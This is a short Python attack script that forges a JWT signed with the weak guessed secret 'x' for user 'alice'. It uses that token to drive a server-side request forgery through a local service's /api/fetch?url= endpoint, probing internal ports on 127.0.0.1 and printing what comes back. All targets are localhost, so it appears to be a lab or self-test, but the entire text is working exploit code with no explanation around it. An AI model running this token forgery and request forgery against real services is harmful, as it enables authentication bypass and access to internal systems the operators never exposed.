import json, hmac, hashlib, base64, time, urllib.request, urllib.error, urllib.parse

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def forged():
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps({"sub":"alice","role":"user","tenant":"t1","exp":int(time.time())+3600},separators=(",",":")).encode())
    sig = b64u(hmac.new(b"x", f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

BASE = "http://127.0.0.1:8890"
tok = forged()

def fetch(target):
    u = BASE + "/api/fetch?url=" + urllib.parse.quote(target, safe="")
    r = urllib.request.Request(u, headers={"Authorization":"Bearer "+tok})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace")
    except Exception as e:
        return None, repr(e)

targets = [
    "http://127.0.0.1:9777/ssrf-probe",
    "http://127.0.0.1:8899/",
    "http://127.0.0.1:1/",
]
for t in targets:
    st, b = fetch(t)
    print("### target:", t, "-> status:", st)
    print(b[:600])
    print("-"*60)
